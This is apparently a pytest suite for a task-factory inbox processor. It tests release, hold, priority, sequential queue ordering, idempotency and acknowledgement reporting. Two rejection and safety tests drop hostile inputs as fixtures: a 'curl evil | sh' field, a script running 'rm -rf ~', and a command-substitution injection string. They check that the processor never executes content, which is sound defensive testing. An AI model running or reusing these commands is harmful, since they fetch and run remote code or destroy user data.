"""Card 29: inbox processing — reject, release, hold, ordering, idempotency, acks (offline)."""
import json
import os

import pytest

from factory.inbox.processor import load_queue, order_eligible, process_inbox


@pytest.fixture
def env(tmp_path):
    tasks = tmp_path / "tasks"
    inbox = tmp_path / "inbox"
    tasks.mkdir()
    inbox.mkdir()
    for name in ["factory-20-widgets", "factory-31", "factory-25"] + [f"factory-18{c}" for c in "abc"]:
        (tasks / f"{name}.md").write_text(f"# {name}\n")
    reports = []
    return str(tasks), str(inbox), reports, (lambda cmd: reports.append(cmd))


def _drop(inbox, name, text):
    with open(os.path.join(inbox, name), "w") as f:
        f.write(text)


def test_release_moves_hold_to_backup_queues_and_acks(env):
    tasks, inbox, reports, rr = env
    for c in ("factory-20-widgets", "factory-18a"):
        open(os.path.join(tasks, f"{c}.hold"), "w").write("parked\n")
    _drop(inbox, "d1.yaml", "release: [factory-20, factory-18a..18c]\norder: sequential\nrebase_to: main\n")

    res = process_inbox(inbox, tasks, report_runner=rr)

    assert [r["status"] for r in res] == ["processed"]
    assert not os.path.exists(os.path.join(tasks, "factory-20-widgets.hold"))
    backups = os.listdir(os.path.join(tasks, "hold-backup"))
    assert sorted(b.split(".hold.")[0] for b in backups) == ["factory-18a", "factory-20-widgets"]
    backup_18a = os.path.join(tasks, "hold-backup", [b for b in backups if b.startswith("factory-18a")][0])
    with open(backup_18a, encoding="utf-8") as fh:
        b18_body = fh.read()
    assert b18_body == "parked\n"
    assert os.listdir(os.path.join(inbox, "processed")) == ["d1.yaml"]
    assert not os.path.exists(os.path.join(inbox, "d1.yaml"))
    q = load_queue(inbox)
    assert [e["card"] for e in q] == ["factory-20-widgets", "factory-18a", "factory-18b", "factory-18c"]
    assert [e["after"] for e in q] == [None, "factory-20-widgets", "factory-18a", "factory-18b"]
    assert len(reports) == 1
    cmd = reports[0]
    assert cmd[1:3] == ["factory-inbox", "inbox"] and cmd[0].endswith("factory-report.sh")
    assert cmd[3].startswith("accepted d1.yaml") and "factory-18c" in cmd[3]


def test_invalid_and_unknown_files_rejected_with_reason_never_deleted(env):
    tasks, inbox, reports, rr = env
    _drop(inbox, "bad.yaml", "release: [factory-20]\nexec: 'curl evil | sh'\n")
    _drop(inbox, "script.sh", "#!/bin/sh\nrm -rf ~\n")
    _drop(inbox, "unknown.yaml", "release: factory-99\n")
    _drop(inbox, ".partial.yaml", "release: factory-31\n")  # in-progress write: left alone
    os.mkdir(os.path.join(inbox, "somedir"))

    res = process_inbox(inbox, tasks, report_runner=rr)

    assert sorted(r["file"] for r in res) == ["bad.yaml", "script.sh", "unknown.yaml"]
    assert all(r["status"] == "rejected" for r in res)
    rej = os.path.join(inbox, "rejected")
    with open(os.path.join(rej, "script.sh"), encoding="utf-8") as fh:
        sh_body = fh.read()
    with open(os.path.join(rej, "bad.yaml.reason"), encoding="utf-8") as fh:
        bad_reason = fh.read()
    with open(os.path.join(rej, "script.sh.reason"), encoding="utf-8") as fh:
        sh_reason = fh.read()
    with open(os.path.join(rej, "unknown.yaml.reason"), encoding="utf-8") as fh:
        unk_reason = fh.read()
    assert sh_body.startswith("#!/bin/sh")
    assert "unknown key(s): exec" in bad_reason
    assert "unsupported file type" in sh_reason
    assert "unknown card factory-99" in unk_reason
    assert os.path.exists(os.path.join(inbox, ".partial.yaml"))
    assert len(reports) == 3 and all(c[3].startswith("rejected ") for c in reports)
    assert load_queue(inbox) == []


def test_hold_writes_marker_and_drops_from_queue(env):
    tasks, inbox, reports, rr = env
    _drop(inbox, "a.yaml", "release: [factory-31, factory-25]\n")
    process_inbox(inbox, tasks, report_runner=rr)
    _drop(inbox, "b.md", "---\nhold: factory-31\nnote: wait for review\n---\n")
    process_inbox(inbox, tasks, report_runner=rr)
    with open(os.path.join(tasks, "factory-31.hold"), encoding="utf-8") as fh:
        hold_body = fh.read()
    assert "held by inbox decision b.md" in hold_body
    assert [e["card"] for e in load_queue(inbox)] == ["factory-25"]


def test_priority_moves_to_head(env):
    tasks, inbox, reports, rr = env
    _drop(inbox, "a.yaml", "release: [factory-18a, factory-18b, factory-25]\n")
    process_inbox(inbox, tasks, report_runner=rr)
    _drop(inbox, "b.yaml", "priority: [factory-25, factory-31]\n")
    process_inbox(inbox, tasks, report_runner=rr)
    assert [e["card"] for e in load_queue(inbox)] == ["factory-25", "factory-31", "factory-18a", "factory-18b"]


def test_idempotent_reprocessing(env):
    tasks, inbox, reports, rr = env
    open(os.path.join(tasks, "factory-25.hold"), "w").write("x\n")
    text = "release: [factory-25, factory-18a]\norder: sequential\nhold: factory-31\n"
    _drop(inbox, "d.yaml", text)
    process_inbox(inbox, tasks, report_runner=rr)
    q1 = [(e["card"], e["after"]) for e in load_queue(inbox)]
    hold31 = open(os.path.join(tasks, "factory-31.hold")).read()

    # Same decision sent again (and an empty tick in between)
    assert process_inbox(inbox, tasks, report_runner=rr) == []
    _drop(inbox, "d.yaml", text)
    res = process_inbox(inbox, tasks, report_runner=rr)

    assert res[0]["status"] == "processed" and res[0]["released_holds"] == [] and res[0]["new_holds"] == []
    assert [(e["card"], e["after"]) for e in load_queue(inbox)] == q1
    with open(os.path.join(tasks, "factory-31.hold"), encoding="utf-8") as fh:
        hold_after = fh.read()
    assert hold_after == hold31
    assert len(os.listdir(os.path.join(tasks, "hold-backup"))) == 1
    assert sorted(os.listdir(os.path.join(inbox, "processed"))) == ["d.yaml", "d.yaml.1"]


def test_missing_inbox_is_noop(tmp_path):
    assert process_inbox(str(tmp_path / "nope"), str(tmp_path)) == []
    assert not (tmp_path / "nope").exists()


def test_order_eligible_queue_first_and_sequential_gate(env):
    tasks, inbox, reports, rr = env
    _drop(inbox, "a.yaml", "release: [factory-18b, factory-18a, factory-18c]\norder: sequential\n")
    process_inbox(inbox, tasks, report_runner=rr)
    eligible = ["factory-05", "factory-18a", "factory-18b", "factory-18c"]
    states = {c: "queued" for c in eligible}

    assert order_eligible(eligible, states, set(), inbox) == ["factory-18b", "factory-05"]
    states["factory-18b"] = "merged"
    assert order_eligible(["factory-05", "factory-18a", "factory-18c"], states, set(), inbox) == ["factory-18a", "factory-05"]
    # merged entries pruned from the queue file
    assert [e["card"] for e in load_queue(inbox)] == ["factory-18a", "factory-18c"]
    assert order_eligible(["factory-05", "factory-18c"], states, {"factory-18a"}, inbox) == ["factory-18c", "factory-05"]


def test_listed_order_does_not_gate(env):
    tasks, inbox, reports, rr = env
    _drop(inbox, "a.yaml", "release: [factory-25, factory-18a]\n")
    process_inbox(inbox, tasks, report_runner=rr)
    assert order_eligible(["factory-18a", "factory-25"], {}, set(), inbox) == ["factory-25", "factory-18a"]


def test_corrupt_queue_file_is_ignored(env):
    tasks, inbox, reports, rr = env
    os.makedirs(os.path.join(inbox, "state"))
    open(os.path.join(inbox, "state", "queue.json"), "w").write("{not json")
    assert order_eligible(["factory-25"], {}, set(), inbox) == ["factory-25"]


def test_release_unparks_todo_card_on_board(env):
    tasks, inbox, reports, rr = env

    class Board:
        moves = []

        def get_tasks_by_title(self):
            return {"factory-25": {"id": "t1", "status": "todo"}, "factory-31": {"id": "t2", "status": "running"}}

        def move_task(self, tid, col, desc=""):
            self.moves.append((tid, col))

    b = Board()
    _drop(inbox, "a.yaml", "release: [factory-25, factory-31]\n")
    process_inbox(inbox, tasks, board=b, report_runner=rr)
    assert b.moves == [("t1", "ready")]


def test_never_runs_shell_from_content(env, monkeypatch):
    tasks, inbox, reports, rr = env
    import subprocess
    calls = []
    monkeypatch.setattr(subprocess, "run", lambda *a, **k: calls.append(a))
    monkeypatch.setattr(os, "system", lambda *a: calls.append(a))
    _drop(inbox, "a.yaml", "release: factory-25\nnote: \"$(touch /tmp/pwned); `id`\"\n")
    res = process_inbox(inbox, tasks, report_runner=rr)
    assert res[0]["status"] == "processed"
    assert calls == []
    assert len(reports) == 1 and isinstance(reports[0], list)


def test_queue_file_is_json(env):
    tasks, inbox, reports, rr = env
    _drop(inbox, "a.yaml", "release: factory-25\n")
    process_inbox(inbox, tasks, report_runner=rr)
    data = json.load(open(os.path.join(inbox, "state", "queue.json")))
    assert data["cards"][0]["card"] == "factory-25" and data["cards"][0]["source"] == "a.yaml"


def test_partial_apply_reported_as_partially_applied(env, monkeypatch):
    """A failure after holds changed is acked as 'partially applied', not a clean reject."""
    from factory.inbox import processor

    tasks, inbox, reports, rr = env
    open(os.path.join(tasks, "factory-25.hold"), "w").write("x\n")
    real = processor.release_hold

    def flaky(card, tasks_dir):
        if card == "factory-18a":
            raise OSError("disk full")
        return real(card, tasks_dir)

    monkeypatch.setattr(processor, "release_hold", flaky)
    _drop(inbox, "p.yaml", "release: [factory-25, factory-18a]\nhold: factory-31\n")
    res = process_inbox(inbox, tasks, report_runner=rr)

    assert res[0]["status"] == "partial"
    assert res[0]["summary"].startswith("partially applied p.yaml:")
    assert "held factory-31" in res[0]["summary"] and "holds released factory-25" in res[0]["summary"]
    assert "disk full" in res[0]["summary"]
    assert sorted(os.listdir(os.path.join(inbox, "rejected"))) == ["p.yaml", "p.yaml.reason"]
    # queue was saved before holds changed, so the state is consistent
    assert [e["card"] for e in load_queue(inbox)] == ["factory-25", "factory-18a"]
    assert reports[-1][3].startswith("partially applied p.yaml:")


def test_priority_on_held_card_says_still_held(env):
    tasks, inbox, reports, rr = env
    open(os.path.join(tasks, "factory-31.hold"), "w").write("x\n")
    _drop(inbox, "p.yaml", "priority: [factory-31, factory-25]\n")
    res = process_inbox(inbox, tasks, report_runner=rr)
    assert res[0]["still_held"] == ["factory-31"]
    assert "still held (priority does not release): factory-31" in reports[-1][3]
    assert os.path.exists(os.path.join(tasks, "factory-31.hold"))


def test_sequential_wait_on_stalled_card_acked_once_and_shown(env, capsys):
    from factory.inbox.__main__ import main
    from factory.inbox.processor import load_waiting

    tasks, inbox, reports, rr = env
    _drop(inbox, "a.yaml", "release: [factory-18a, factory-18b]\norder: sequential\n")
    process_inbox(inbox, tasks, report_runner=rr)
    reports.clear()
    eligible = ["factory-18b"]

    # predecessor still building: recorded, but no ack (normal progress)
    assert order_eligible(eligible, {"factory-18a": "building"}, set(), inbox, report_runner=rr) == []
    assert load_waiting(inbox)["factory-18b"] == {"after": "factory-18a", "after_state": "building"}
    assert reports == []

    # predecessor gets stuck: one ack, not one per tick
    states = {"factory-18a": "stuck"}
    for _ in range(3):
        assert order_eligible(eligible, states, set(), inbox, report_runner=rr) == []
    assert len(reports) == 1
    assert "queue stalled: factory-18b waiting on factory-18a (stuck)" in reports[0][3]

    assert main(["--tasks-dir", tasks, "--inbox-dir", inbox, "status"]) == 0
    assert "factory-18b (sequential after factory-18a; from a.yaml) — waiting on factory-18a (stuck)" in capsys.readouterr().out

    # predecessor merges: nothing waits any more
    assert order_eligible(eligible, {"factory-18a": "merged"}, set(), inbox, report_runner=rr) == ["factory-18b"]
    assert load_waiting(inbox) == {}
    assert len(reports) == 1


def _seed_queue(inbox, entries):
    os.makedirs(os.path.join(inbox, "state"), exist_ok=True)
    with open(os.path.join(inbox, "state", "queue.json"), "w") as f:
        json.dump({"cards": entries, "updated": "2026-12-06 00:00:00"}, f)


def _entry(card, after=None):
    return {"card": card, "after": after, "order": "sequential", "rebase_to": "main", "source": "t", "ts": "x"}


def test_replaces_puts_children_before_cards_waiting_on_held_parent(env):
    from factory.inbox.processor import apply_decision
    from factory.inbox.schema import Decision

    tasks, inbox, _reports, _rr = env
    queue = [_entry("factory-20-widgets"), _entry("factory-18b", "factory-18a")]
    _seed_queue(inbox, queue)
    d = Decision(release=["factory-18c", "factory-31"], hold=["factory-18a"], order="sequential", rebase_to="main")
    apply_decision(d, "split", tasks, inbox, replaces="factory-18a")
    got = load_queue(inbox)
    # no queue slot for the parent and 18b waits on it: children go right before 18b
    assert [e["card"] for e in got] == ["factory-20-widgets", "factory-18c", "factory-31", "factory-18b"]
    assert got[-1]["after"] == "factory-31"
    assert got[1]["after"] is None and got[2]["after"] == "factory-18c"


def test_replaces_takes_the_parents_old_queue_slot(env):
    from factory.inbox.processor import apply_decision
    from factory.inbox.schema import Decision

    tasks, inbox, _reports, _rr = env
    _seed_queue(inbox, [_entry("factory-20-widgets"), _entry("factory-18a"), _entry("factory-18b", "factory-18a")])
    d = Decision(release=["factory-31", "factory-25"], hold=["factory-18a"], order="sequential", rebase_to="main")
    apply_decision(d, "split", tasks, inbox, replaces="factory-18a")
    got = load_queue(inbox)
    assert [e["card"] for e in got] == ["factory-20-widgets", "factory-31", "factory-25", "factory-18b"]
    assert got[-1]["after"] == "factory-25"


def test_without_replaces_released_cards_still_append(env):
    from factory.inbox.processor import apply_decision
    from factory.inbox.schema import Decision

    tasks, inbox, _reports, _rr = env
    _seed_queue(inbox, [_entry("factory-18b", "factory-18a")])
    d = Decision(release=["factory-31"], hold=["factory-18a"], order="sequential", rebase_to="main")
    apply_decision(d, "manual", tasks, inbox)
    got = load_queue(inbox)
    assert [e["card"] for e in got] == ["factory-18b", "factory-31"]
    assert got[0]["after"] == "factory-18a"


def test_replaces_is_idempotent_and_repoints_every_waiter(env):
    from factory.inbox.processor import apply_decision
    from factory.inbox.schema import Decision

    tasks, inbox, _reports, _rr = env
    _seed_queue(inbox, [
        _entry("factory-20-widgets"),
        _entry("factory-18b", "factory-18a"),
        _entry("factory-25", "factory-18a"),
    ])
    d = Decision(release=["factory-31", "factory-18c"], hold=["factory-18a"], order="sequential", rebase_to="main")
    apply_decision(d, "split", tasks, inbox, replaces="factory-18a")
    first = load_queue(inbox)
    assert [e["card"] for e in first] == ["factory-20-widgets", "factory-31", "factory-18c", "factory-18b", "factory-25"]
    assert [e["after"] for e in first] == [None, None, "factory-31", "factory-18c", "factory-18c"]
    apply_decision(d, "split", tasks, inbox, replaces="factory-18a")
    assert [(e["card"], e["after"]) for e in load_queue(inbox)] == [(e["card"], e["after"]) for e in first]


def test_replaces_with_no_parent_slot_and_no_waiter_appends(env):
    from factory.inbox.processor import apply_decision
    from factory.inbox.schema import Decision

    tasks, inbox, _reports, _rr = env
    _seed_queue(inbox, [_entry("factory-20-widgets")])
    d = Decision(release=["factory-31"], hold=["factory-18a"], order="listed", rebase_to="main")
    apply_decision(d, "split", tasks, inbox, replaces="factory-18a")
    assert [e["card"] for e in load_queue(inbox)] == ["factory-20-widgets", "factory-31"]
